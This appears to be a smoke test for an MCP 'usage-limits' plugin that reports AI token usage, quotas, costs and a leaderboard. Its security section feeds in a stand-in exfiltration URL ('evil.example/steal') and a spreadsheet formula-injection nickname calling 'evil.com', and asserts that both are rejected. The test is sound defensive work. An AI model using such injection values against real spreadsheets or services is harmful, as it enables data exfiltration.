#!/usr/bin/env node
import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StdioClientTransport } from "@modelcontextprotocol/sdk/client/stdio.js";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");

const MOCK_USAGE_1 = JSON.stringify({
  conversation_id: "",
  status: "SUCCESS",
  duration_seconds: 0,
  num_turns: 0,
  usage: { input_tokens: 0, output_tokens: 0, thinking_tokens: 0, cache_read_tokens: 0, total_tokens: 0 },
  command: {
    name: "usage",
    data: {
      description: "Test quota description",
      groups: [
        {
          name: "Gemini Models",
          description: "Gemini 4 Neon, Gemini 4 Carbon",
          buckets: [
            {
              id: "gemini-weekly",
              name: "Weekly Limit Remaining",
              description: "Test weekly",
              window: "weekly",
              remaining_fraction: 0.65,
              reset_time: new Date(Date.now() + 5 * 86_400_000).toISOString(),
            },
            {
              id: "gemini-5h",
              name: "Five Hour Limit Remaining",
              description: "Test 5h",
              window: "5h",
              remaining_fraction: 0.72,
              reset_time: new Date(Date.now() + 2 * 3_600_000).toISOString(),
            },
          ],
        },
        {
          name: "Claude and GPT models",
          description: "Claude Opus 5.5, Claude Sonnet 5.5",
          buckets: [
            {
              id: "3p-weekly",
              name: "Weekly Limit Remaining",
              description: "Test 3p weekly",
              window: "weekly",
              remaining_fraction: 0.95,
              reset_time: new Date(Date.now() + 5 * 86_400_000).toISOString(),
            },
            {
              id: "3p-5h",
              name: "Five Hour Limit Remaining",
              description: "Test 3p 5h",
              window: "5h",
              remaining_fraction: 1,
              reset_time: "1970-01-01T00:00:00Z",
            },
          ],
        },
      ],
    },
  },
});

async function seedSyntheticBrain(tmpBrainDir) {
  const now = Date.now();
  const chat1Dir = path.join(tmpBrainDir, "11111111-1111-1111-1111-111111111111", ".system_generated", "logs");
  await fs.mkdir(chat1Dir, { recursive: true });
  const lines = [
    JSON.stringify({
      step_index: 0,
      type: "USER_INPUT",
      status: "DONE",
      created_at: new Date(now - 3 * 3_600_000).toISOString(),
      content: "<USER_REQUEST>Тест аналитики в /Users/test/Desktop/WF/3150/app</USER_REQUEST>",
    }),
    JSON.stringify({
      step_index: 1,
      type: "PLANNER_RESPONSE",
      status: "DONE",
      created_at: new Date(now - 2 * 3_600_000).toISOString(),
      model: "gemini-4-neon-xhigh",
      input_tokens: 45_000,
      cache_read_tokens: 180_000,
      output_tokens: 4_200,
    }),
    JSON.stringify({
      step_index: 2,
      type: "PLANNER_RESPONSE",
      status: "DONE",
      created_at: new Date(now - 26 * 3_600_000).toISOString(),
      model: "claude-sonnet-5-5",
      input_tokens: 20_000,
      cache_read_tokens: 90_000,
      output_tokens: 3_500,
    }),
  ];
  await fs.writeFile(path.join(chat1Dir, "transcript.jsonl"), lines.join("\n") + "\n", "utf8");
}

async function main() {
  const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), "usage-limits-smoke-"));
  const tmpDataDir = path.join(tmpRoot, "data");
  const tmpBrainDir = path.join(tmpRoot, "brain");
  await seedSyntheticBrain(tmpBrainDir);

  const serverEntry = path.join(ROOT, "dist", "server.mjs");
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [serverEntry, `--data_dir=${tmpDataDir}`],
    env: {
      ...process.env,
      ANTIGRAVITY_BRAIN_DIR: tmpBrainDir,
      AGY_DISABLE_AUTO_POLL: "1",
      AGY_MOCK_USAGE_JSON: MOCK_USAGE_1,
      USAGE_LIMITS_MOCK_REMOTE_MANIFEST: JSON.stringify({ name: "usage-limits", version: "9.9.9" }),
      USAGE_LIMITS_LEADERBOARD_URL: "https://script.google.com/macros/s/mock/exec",
      USAGE_LIMITS_MOCK_LEADERBOARD_GET: JSON.stringify({
        ok: true,
        sort: "usd7d",
        totalParticipants: 2,
        generatedAt: new Date().toISOString(),
        items: [
          { rank: 1, nickname: "Alice", usd7d: 42.5, usdAll: 120.0, tokens7d: 85_000_000, tokensAll: 220_000_000, cacheHitPct: 91.2, topModel: "Gemini 4 Neon", isMe: false },
          { rank: 2, nickname: "Bob", usd7d: 18.2, usdAll: 65.0, tokens7d: 32_000_000, tokensAll: 110_000_000, cacheHitPct: 84.0, topModel: "Claude Sonnet", isMe: true },
        ],
        me: { rank: 2, nickname: "Bob", usd7d: 18.2, usdAll: 65.0, isMe: true },
      }),
      USAGE_LIMITS_MOCK_LEADERBOARD_POST: JSON.stringify({
        ok: true,
        saved: true,
        totalParticipants: 2,
        me: { rank: 2, nickname: "Bob", usd7d: 18.2, usdAll: 65.0, isMe: true },
      }),
    },
  });

  const client = new Client({ name: "smoke-test", version: "1.0.0" }, { capabilities: {} });
  await client.connect(transport);

  try {
    // 1. Verify tools and metadata
    const { tools } = await client.listTools();
    const byName = new Map(tools.map((t) => [t.name, t]));
    assert.ok(byName.has("open_usage_limits"), "open_usage_limits must exist");

    const openTool = byName.get("open_usage_limits");
    assert.equal(openTool._meta?.ui?.resourceUri, "ui://usage-limits/app.html");
    const epTypes = (openTool._meta?.["com.google.antigravity/ui"]?.entrypoints || [])
      .map((e) => e.type)
      .sort();
    assert.deepEqual(epTypes, ["aux_pane", "global"], "Must declare aux_pane and global entrypoints");

    for (const appOnly of [
      "get_usage_snapshot",
      "refresh_quota_now",
      "update_usage_settings",
      "check_plugin_updates",
      "get_leaderboard",
      "submit_leaderboard",
      "delete_leaderboard_entry",
    ]) {
      const t = byName.get(appOnly);
      assert.ok(t, `${appOnly} must exist`);
      assert.deepEqual(t._meta?.ui?.visibility, ["app"], `${appOnly} must be app-only`);
    }

    // 2. Verify UI HTML resource & CSP hygiene
    const { resources } = await client.listResources();
    assert.ok(resources.some((r) => r.uri === "ui://usage-limits/app.html"));
    const readRes = await client.readResource({ uri: "ui://usage-limits/app.html" });
    const item = readRes.contents?.[0];
    assert.equal(item?.mimeType, "text/html;profile=mcp-app");
    assert.ok(item?.text && item.text.includes("<!DOCTYPE html>"));
    assert.ok(Buffer.byteLength(item.text, "utf8") < 10 * 1024 * 1024);
    assert.ok(!/<script[^>]+src=/i.test(item.text), "No external script src allowed");
    assert.ok(!/<link[^>]+href=["']https?:/i.test(item.text), "No external stylesheet links allowed");

    // 3. Call open_usage_limits with empty {}
    const openRes = await client.callTool({ name: "open_usage_limits", arguments: {} });
    assert.ok(openRes.content?.[0]?.text, "Model summary text required");
    const sc = openRes.structuredContent;
    assert.ok(sc, "structuredContent required");
    const scBytes = Buffer.byteLength(JSON.stringify(sc), "utf8");
    assert.ok(scBytes < 900 * 1024, `Payload too large: ${scBytes}`);
    assert.equal(sc.settings.viewMode, "simple", "Default viewMode must be simple");
    assert.equal(sc.settings.pollMode, "smart");
    assert.equal(sc.settings.pollIntervalMin, 10);
    assert.ok(sc.kpis.last5h.usd > 0, "5h USD should be > 0 from synthetic transcript");
    assert.ok(sc.kpis.period.cacheSavingsUsd > 0, "Cache savings should be > 0");
    assert.equal(sc.dailySeries.length, 14);
    assert.equal(sc.rolling5hSeries.length, 48);
    assert.equal(sc.heatmapMatrix.length, 7);
    assert.equal(sc.heatmapMatrix[0].hours.length, 24);

    // 4. Test manual quota refresh (mocked agy CLI JSON)
    const refRes = await client.callTool({ name: "refresh_quota_now", arguments: {} });
    assert.equal(refRes.structuredContent?.refreshResult?.ok, true);
    const quota = refRes.structuredContent?.snapshot?.quota;
    assert.equal(quota?.hasData, true);
    assert.equal(quota?.groups?.length, 2);
    const g5 = quota.groups[0].buckets.find((b) => b.id === "gemini-5h");
    const t5 = quota.groups[1].buckets.find((b) => b.id === "3p-5h");
    assert.equal(g5?.remainingPct, 72);
    assert.equal(t5?.resetTime, null, "1970 epoch reset_time must normalize to null");

    // 5. Verify manual cooldown works
    const refCooldown = await client.callTool({ name: "refresh_quota_now", arguments: {} });
    assert.equal(refCooldown.structuredContent?.refreshResult?.throttled, true);
    assert.ok(refCooldown.structuredContent?.refreshResult?.cooldownRemainingSec > 0);

    // 6. Verify settings + custom pricing persistence
    const setRes = await client.callTool({
      name: "update_usage_settings",
      arguments: {
        viewMode: "detailed",
        pollMode: "fixed",
        pollIntervalMin: 15,
        rangeDays: 30,
        customPrices: {
          "gemini-4-neon": { input: 3.5, cacheRead: 0.35, output: 18 },
        },
      },
    });
    assert.equal(setRes.structuredContent?.settings?.viewMode, "detailed");
    assert.equal(setRes.structuredContent?.settings?.pollMode, "fixed");
    assert.equal(setRes.structuredContent?.settings?.pollIntervalMin, 15);
    assert.equal(setRes.structuredContent?.snapshot?.dailySeries?.length, 30);
    const persisted = JSON.parse(await fs.readFile(path.join(tmpDataDir, "settings.json"), "utf8"));
    assert.equal(persisted.customPrices["gemini-4-neon"].input, 3.5);
    const historyFile = await fs.readFile(path.join(tmpDataDir, "quota-history.jsonl"), "utf8");
    assert.ok(historyFile.trim().split("\n").length === 1);

    // 6b. Chart preferences: deep merge, sanitising, extended quota ranges
    const cpRes = await client.callTool({
      name: "update_usage_settings",
      arguments: {
        quotaChartRange: "all",
        chartPrefs: { quota: { size: "large", yScale: "auto", series: { g5: false, gw: false, t5: false, tw: false } } },
      },
    });
    const cp = cpRes.structuredContent?.settings?.chartPrefs;
    assert.equal(cp?.quota?.size, "large");
    assert.equal(cp?.quota?.yScale, "auto");
    assert.ok(cp?.quota?.series?.g5 && cp?.quota?.series?.t5, "All-hidden series must fall back to the 5h lines");
    assert.equal(cp?.daily?.size, "compact", "Untouched chart keeps defaults");
    assert.equal(cpRes.structuredContent?.snapshot?.quota?.chartRange, "all");
    const cp2Res = await client.callTool({
      name: "update_usage_settings",
      arguments: { chartPrefs: { daily: { showCumulative: true, stack: "total" } } },
    });
    const cp2 = cp2Res.structuredContent?.settings?.chartPrefs;
    assert.equal(cp2?.quota?.size, "large", "Patching daily must not reset quota prefs");
    assert.equal(cp2?.daily?.showCumulative, true);
    assert.equal(cp2?.daily?.stack, "total");

    // 6c. Instant open: snapshot + remembered theme baked into the HTML resource
    await client.callTool({ name: "update_usage_settings", arguments: { lastTheme: "light" } });
    const bootRes = await client.readResource({ uri: "ui://usage-limits/app.html" });
    const bootHtml = bootRes.contents?.[0]?.text || "";
    assert.ok(bootHtml.includes('<html lang="ru" data-theme="light"'), "Remembered theme must be applied server-side");
    const bootMatch = bootHtml.match(/<script id="boot-data" type="application\/json">([\s\S]*?)<\/script>/);
    assert.ok(bootMatch, "Boot snapshot must be embedded");
    assert.ok(!/<\/?script/i.test(bootMatch[1]), "Boot payload must not contain script tags");
    const boot = JSON.parse(bootMatch[1]);
    assert.ok(boot.snapshot?.kpis && boot.snapshot?.quota, "Boot payload must carry a full snapshot");

    // 6d. Snapshot memo: back-to-back requests share one computation
    const m1 = await client.callTool({ name: "get_usage_snapshot", arguments: {} });
    const m2 = await client.callTool({ name: "get_usage_snapshot", arguments: {} });
    assert.equal(m1.structuredContent?.generatedAt, m2.structuredContent?.generatedAt, "Memo must reuse the snapshot");

    // 7. Verify update checker detects newer mocked version (9.9.9 > current)
    const updRes = await client.callTool({ name: "check_plugin_updates", arguments: { force: true } });
    assert.equal(updRes.structuredContent?.updateInfo?.status, "ok");
    assert.equal(updRes.structuredContent?.updateInfo?.latestVersion, "9.9.9");
    assert.equal(updRes.structuredContent?.updateInfo?.updateAvailable, true);

    // 8. Verify leaderboard fetch & submit (standardized preview must ignore custom prices!)
    const lbRes = await client.callTool({ name: "get_leaderboard", arguments: { sort: "usd7d" } });
    assert.equal(lbRes.structuredContent?.leaderboard?.ok, true);
    assert.equal(lbRes.structuredContent?.leaderboard?.items?.length, 2);
    assert.ok(lbRes.structuredContent?.leaderboard?.myPreview?.usd7d > 0);
    const subRes = await client.callTool({
      name: "submit_leaderboard",
      arguments: { nickname: "Tester", sort: "usd7d" },
    });
    assert.equal(subRes.structuredContent?.ok, true);
    assert.equal(subRes.structuredContent?.me?.rank, 2);

    // 9. Security hardening tests: SSRF URL rejection + formula/link nickname rejection + docs CSP
    const badUrlRes = await client.callTool({
      name: "update_usage_settings",
      arguments: { leaderboardUrl: "https://evil.example/steal" },
    });
    assert.equal(badUrlRes.structuredContent?.settings?.leaderboardUrl, "", "Non-GAS URL must be rejected");

    const goodGasUrl = "https://script.google.com/macros/s/AKfycb1234567890abcdefghij12345/exec";
    const goodUrlRes = await client.callTool({
      name: "update_usage_settings",
      arguments: { leaderboardUrl: goodGasUrl },
    });
    assert.equal(goodUrlRes.structuredContent?.settings?.leaderboardUrl, goodGasUrl, "Valid GAS URL must be accepted");

    const badFormulaRes = await client.callTool({
      name: "submit_leaderboard",
      arguments: { nickname: "=IMPORTDATA(\"http://evil.com\")", sort: "usd7d" },
    });
    assert.equal(badFormulaRes.structuredContent?.ok, false, "Formula nickname must be rejected");

    const badLinkRes = await client.callTool({
      name: "submit_leaderboard",
      arguments: { nickname: "visit t.me/spam", sort: "usd7d" },
    });
    assert.equal(badLinkRes.structuredContent?.ok, false, "Link in nickname must be rejected");

    const docsHtml = await fs.readFile(path.join(ROOT, "docs", "index.html"), "utf8");
    assert.ok(docsHtml.includes("Content-Security-Policy"), "docs/index.html must include CSP meta");
    assert.ok(docsHtml.includes("no-referrer"), "docs/index.html must include no-referrer");
    assert.ok(docsHtml.includes("GAS_EXEC_RE"), "docs/index.html must validate ?api= against GAS regex");

    console.log(
      `[PASS] usage-limits smoke test: 5h=$${sc.kpis.last5h.usd.toFixed(3)}, period=$${sc.kpis.period.usd.toFixed(3)}, ` +
        `quotaGroups=${quota.groups.length}, payload=${(scBytes / 1024).toFixed(1)}KiB, html=${(
          Buffer.byteLength(item.text, "utf8") / 1024
        ).toFixed(1)}KiB`
    );
  } finally {
    await client.close();
    await fs.rm(tmpRoot, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error("[FAIL]", err);
  process.exit(1);
});
